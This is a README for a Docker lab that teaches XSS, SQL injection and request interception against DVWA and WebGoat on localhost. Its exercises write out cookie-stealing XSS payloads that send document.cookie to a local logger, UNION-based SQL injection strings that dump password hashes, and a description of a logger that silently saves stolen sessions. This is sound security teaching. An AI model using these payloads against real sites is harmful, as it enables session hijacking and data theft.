# Web Application Security — Lab Environment

> **Educational use only.**

Cybersecurity lab for learning:
  - Cross-Site Scripting (XSS), 
  - SQL Injection**,
  - HTTP request interception, and session hijacking. 

This project uses Docker to run industry-standard practice targets: **DVWA** and **WebGoat**.

---

## Quick Start

```bash
# 1. Start the lab containers
docker compose up -d

# 2. Wait 1–2 minutes for services to initialize
docker compose logs -f

# 3. Open your browser and go to DVWA setup
open http://localhost:4280/setup.php
# Create/Reset Database → Login: admin / password

# 4. In a new terminal, start the cookie logger
node cookie_logger.js

# 5. Configure your browser to use Burp proxy (127.0.0.1:8080)
# Then head to Exercise 1 in the README below
```

---

## What You Will Learn

By completing this lab you will be able to:

- **Explain XSS** — Demonstrate cookie theft via reflected and stored XSS payloads
- **Execute SQL Injection** — Extract sensitive data from a database
- **Intercept HTTP traffic** — Use Burp Suite or OWASP ZAP to modify requests
- **Understand session hijacking** — Why the `HttpOnly` flag and input validation matter
- **Use DVWA & WebGoat** — Industry-standard vulnerable applications for security training

---

## Prerequisites

| Requirement | Notes |
|---|---|
| **Basic HTML/JavaScript** | Need to know what a `<script>` tag is |
| **Basic HTTP knowledge** | GET/POST, headers, cookies |
| **Docker Desktop** | [macOS/Windows](https://www.docker.com/products/docker-desktop/) · Linux: `sudo apt install docker.io docker-compose-plugin` |
| **Node.js v22+** | For the cookie logger (`node --version`) |
| **Firefox** (recommended) | Chrome blocks some XSS payloads with its built-in XSS auditor |

**No prior security experience required.** If you don't know what HTTP cookies are, you'll learn in Exercise 1.

---

## Lab Architecture

```
Your Browser (Firefox + Burp Suite proxy)
        │
        ├─────► DVWA (http://localhost:4280)
        │       Intentionally vulnerable PHP app
        │       Username: admin / Password: password
        │
        ├─────► WebGoat (http://localhost:8090/WebGoat)
        │       Interactive security lessons
        │
        └─────► Cookie Logger (http://localhost:8000)
                Listens for stolen cookies
                (started with: node cookie_logger.js)

Your Machine (Burp Suite proxy intercepts traffic)
        ↕ (modify requests before sending)
        Port 127.0.0.1:8080
```

---

## Step 1: Start the Lab Containers

First, verify Docker is installed:

```bash
docker --version
# Expected output: Docker version 24.0.0 or later
```

Then start all services:

```bash
docker compose up -d
```

Wait 1–2 minutes. To check if services are ready:

```bash
docker compose logs
```

### Services

| Service | URL | Credentials |
|---|---|---|
| **DVWA** | http://localhost:4280 | `admin` / `password` |
| **WebGoat** | http://localhost:8090/WebGoat | Register on first visit |

### Initialize DVWA Database (First Time Only)

1. Go to http://localhost:4280 → you'll see a setup page
2. Click **Create / Reset Database** at the bottom
3. Wait for confirmation, then log in with `admin` / `password`
4. Click **DVWA Security** (left sidebar) → Set level to **Low** → Submit

---

## Step 2: Install a Web Proxy (Burp Suite or ZAP)

A proxy tool lets you see and modify every HTTP request. This is **essential** for Exercise 4.

### Option A: Burp Suite Community (Recommended)

1. Download: https://portswigger.net/burp/communitydownload
2. Launch Burp → **Proxy** tab → confirm it listens on `127.0.0.1:8080`
3. Configure your browser to use this proxy (see table below)
4. Visit http://burp → download the CA certificate
5. Import it into Firefox:
   - **Firefox:** Settings → Privacy & Security → Certificates → View Certificates → Import → select file → check "Trust this CA"
   - **Chrome:** Settings → Security → Manage Certificates → Import → select file

This lets Burp decrypt HTTPS traffic.

### Option B: OWASP ZAP

Download: https://www.zaproxy.org/download/ → default proxy is `127.0.0.1:8080`

### Browser Proxy Configuration

| Browser | Steps |
|---|---|
| **Firefox** | Settings → Network Settings → Manual proxy configuration → HTTP Proxy: `127.0.0.1`, Port: `8080` |
| **Chrome** | Settings → System → Proxy settings (opens OS proxy panel) |
| **Any browser** | Install **FoxyProxy** extension for easy on/off switching |

---

## Step 3: Start the Cookie Logger

Open a **new terminal** and keep this running:

```bash
node cookie_logger.js
```

You should see:

```
Auth data logger running on http://localhost:8000
Waiting for cookies, tokens, or auth data...
```

It accepts three query parameters:
- `?cookie=...` — session cookies
- `?token=...` — JWT or auth tokens  
- `?data=...` — arbitrary encoded data

Stolen data is printed to the terminal **and** saved to `stolen_auth_data.txt`.

---

## Lab Exercises

### Exercise 1: Reflected XSS — Cookie Theft

**Goal:** Inject a JavaScript payload and steal the session cookie.

**What is XSS?** Cross-Site Scripting happens when user-supplied input is rendered without sanitization. The browser executes injected scripts.

**Steps:**

1. Log in to DVWA at http://localhost:4280 with `admin` / `password`
2. Click **XSS (Reflected)** in the left sidebar
3. Type your name (e.g., "Alice") and submit
   - Notice your input appears in the URL: `http://localhost:4280/vulnerabilities/xss_r/?name=Alice`
4. Test if the page is vulnerable by pasting this URL:
   ```
   http://localhost:4280/vulnerabilities/xss_r/?name=<script>alert('XSS')</script>
   ```
   You should see an alert box pop up ✓

5. Now steal the session cookie using this payload:
   ```
   http://localhost:4280/vulnerabilities/xss_r/?name=<script>new Image().src='http://localhost:8000/?cookie='+encodeURIComponent(document.cookie)</script>
   ```
   
6. **Check the cookie logger terminal** — you should see the session cookie printed:
   ```
   [2026-02-26T14:00:00.000Z] COOKIE received:
     PHPSESSID=abc123def456...
   ```

**What happened?**
- The injected `<script>` tag runs in the victim's browser
- `document.cookie` returns the session cookie
- The payload sends it to your logger by loading a fake "image" (browsers load images silently)
- The server never knew the difference

**Learn more:**
- Try setting DVWA Security Level to **Medium**. Does the payload still work? Why?
- Click **View Source** on the exercise page to see what filtering was added

---

### Exercise 2: Stored XSS — Persistent Malicious Script

**Goal:** Save a malicious script in the database so it runs for **every visitor**.

**What's the difference from reflected XSS?**
- Reflected XSS: only fires when victim clicks your crafted link
- **Stored XSS:** saved in database, fires for every user who views the page (much more dangerous)

**Steps:**

1. In DVWA, click **XSS (Stored)**
2. You see a guest book with **Name** and **Message** fields
3. Put the cookie-stealing payload in the **Message** field (50-character limit). Use this short payload:
   ```html
   <script src="http://localhost:8000/s"></script>
   ```
   The cookie logger serves a script at `/s` that steals the cookie. If you have more space, you can use the inline version:
   ```html
   <script>new Image().src='http://localhost:8000/?cookie='+encodeURIComponent(document.cookie)</script>
   ```
4. Enter any name (e.g., `test`) and submit
5. **Reload the page** — the script fires again automatically
6. Check your cookie logger — it receives the cookie every reload

**Why this is dangerous:**
Imagine this is a public comments section. Every user who visits sends their session cookie to the attacker. The attacker can then hijack their account without knowing their password.

**Learn more:**
- Open Developer Tools (F12) → **Network** tab → reload the page
- Can you spot the request to `localhost:8000`? 
- What information does the browser leak about the victim?

---

### Exercise 3: SQL Injection — Extracting Database Data

**Goal:** Use SQL injection to dump all usernames and password hashes.

**What is SQL Injection?** When user input is concatenated directly into SQL queries, attackers can close the string early and inject their own SQL.

Vulnerable query:
```sql
SELECT * FROM users WHERE user_id = '<input>'
```

An attacker enters: `1' OR '1'='1` → becomes `SELECT * FROM users WHERE user_id = '1' OR '1'='1'` (always true, returns all rows)

**Steps:**

1. In DVWA, click **SQL Injection**
2. Enter `1` and submit — you see one user record ✓
3. Now inject SQL to return all records. Enter:
   ```
   1' OR '1'='1
   ```
   All users appear ✓

4. Extract usernames and hashes. Enter:
   ```
   1' UNION SELECT user, password FROM users-- -
   ```
   You see all users with their MD5-hashed passwords ✓

**What you learned:**
Never trust user input in SQL queries. **Parameterized queries** (prepared statements) prevent this completely.

**Learn more:**
- Copy one MD5 hash and search on [CrackStation](https://crackstation.net/)
- Can you recover the plaintext password? Why is plain hashing (without salt) not enough?

---

### Exercise 4: HTTP Request Interception with Burp Suite

**Goal:** Intercept a login request and modify it before the server receives it.

**Before starting:** Log out of DVWA or open a Private/Incognito window configured to use Burp.

**Steps:**

1. Confirm Burp is running and your browser is proxied to `127.0.0.1:8080`
2. In Burp, go to **Proxy → Intercept** → click **Intercept is on**
3. In your browser, visit http://localhost:4280 and submit the login form with wrong credentials:
   ```
   Username: admin
   Password: wrongpassword
   ```
4. Burp intercepts the request. You see:
   ```
   POST /login.php HTTP/1.1
   ...
   username=admin&password=wrongpassword
   ```
5. Change `wrongpassword` to `password` in Burp's request editor
6. Click **Forward** — the modified request reaches the server and you log in ✓

**What you learned:**
The browser is **not** a security boundary. Anything sent by the browser can be intercepted and modified. **Server-side validation is mandatory.**

**Learn more:**
- Browse DVWA with Intercept off
- Check Burp's **Proxy → HTTP history** tab
- How many requests did your browser make?
- Look at the cookies sent with each request — this is exactly what an attacker captures with XSS

---

### Exercise 5: WebGoat Guided Lessons (Optional)

WebGoat provides step-by-step lessons with hints and built-in answers.

1. Open http://localhost:8090/WebGoat → register an account
2. Go to **(A3) Cross-Site Scripting** in the left menu
3. Complete **lessons 2, 5, and 7** — each has hints if you get stuck
4. After XSS, try the **SQL Injection (intro)** module — it builds on Exercise 3
5. Explore other modules: **CSRF**, **JWT attacks**, **Insecure Deserialization**

---

## Understanding the Cookie Logger

When you run an XSS payload in the victim's browser, it makes a request like:

```
GET /?cookie=PHPSESSID%3Dabc123 HTTP/1.1
Host: localhost:8000
```

The `cookie_logger.js` script:
1. Receives the request
2. Extracts the stolen data
3. Prints it to the terminal
4. Appends it to `stolen_auth_data.txt`
5. Responds with a 1×1 transparent GIF (so no error is visible to the victim)

This is a classic technique — browsers load images silently, making the data theft invisible.

---

## Stopping the Lab

```bash
# Stop containers (keep data)
docker compose down

# Stop and delete database (resets DVWA to clean state)
docker compose down -v
```

---

## Deliverables

If this lab is part of an assignment, prepare a report (PDF or Markdown) with:

1. **Screenshots** — each successful attack (alert box, dumped data, cookie logger output, Burp intercept)
2. **Captured cookies** — relevant lines from `stolen_auth_data.txt`
3. **"Explore further" answers** — 1–2 sentences each
4. **Reflection per exercise:**
   - What vulnerability was exploited?
   - Real-world impact?
   - How would a developer prevent it?

---

## Quick Reference

| Task | Command / URL |
|---|---|
| Start lab | `docker compose up -d` |
| View logs | `docker compose logs -f` |
| Stop lab | `docker compose down` |
| Reset DVWA | `docker compose down -v` |
| DVWA | http://localhost:4280 · `admin` / `password` |
| DVWA setup (first time) | http://localhost:4280/setup.php |
| WebGoat | http://localhost:8090/WebGoat |
| Start cookie logger | `node cookie_logger.js` |
| Cookie logger listens on | http://localhost:8000 |
| Burp proxy | `127.0.0.1:8080` |

---

## Troubleshooting

**DVWA shows setup page or "database not found"**
- Expected on first launch
- Click **Create / Reset Database** at the bottom
- If "Could not connect to database": wait 30–60 seconds for MariaDB to start, then refresh

**WebGoat page never loads**
- WebGoat takes 2–3 minutes to start
- Check progress: `docker compose logs -f webgoat`

**Cookie logger shows nothing**
- Is the logger running? (`node cookie_logger.js` in another terminal)
- Use `http://localhost:8000` not `https`
- Is port 8000 blocked by firewall?

**Burp/ZAP not intercepting traffic**
- Browser proxy set to `127.0.0.1:8080`? 
- Burp: **Proxy → Intercept → Intercept is on**
- For HTTPS: install proxy CA certificate in browser

**XSS alert box doesn't appear**
- DVWA Security Level set to **Low**?
- Use **Firefox** (Chrome has built-in XSS auditor that blocks reflected payloads)
- Check Developer Tools (F12) → Console for blocked scripts

## Further Learning

- [OWASP Top Ten](https://owasp.org/www-project-top-ten/) — 10 most critical web security risks
- [PortSwigger Web Security Academy](https://portswigger.net/web-security) — free hands-on labs (no install required)
- [DVWA Documentation](https://github.com/digininja/DVWA)
- [WebGoat Documentation](https://github.com/WebGoat/WebGoat)
- [Burp Suite Getting Started](https://portswigger.net/burp/documentation/desktop/getting-started)
- [OWASP: A03:2021 Injection](https://owasp.org/Top10/A03_2021-Injection/)
- [CWE-79: Improper Neutralization of Input During Web Page Generation (XSS)](https://cwe.mitre.org/data/definitions/79.html)

---

## License

MIT License — See LICENSE file for details.

This project is for **educational purposes only**. All vulnerable applications (DVWA, WebGoat) are for practice on your own machine or authorized test environments.

---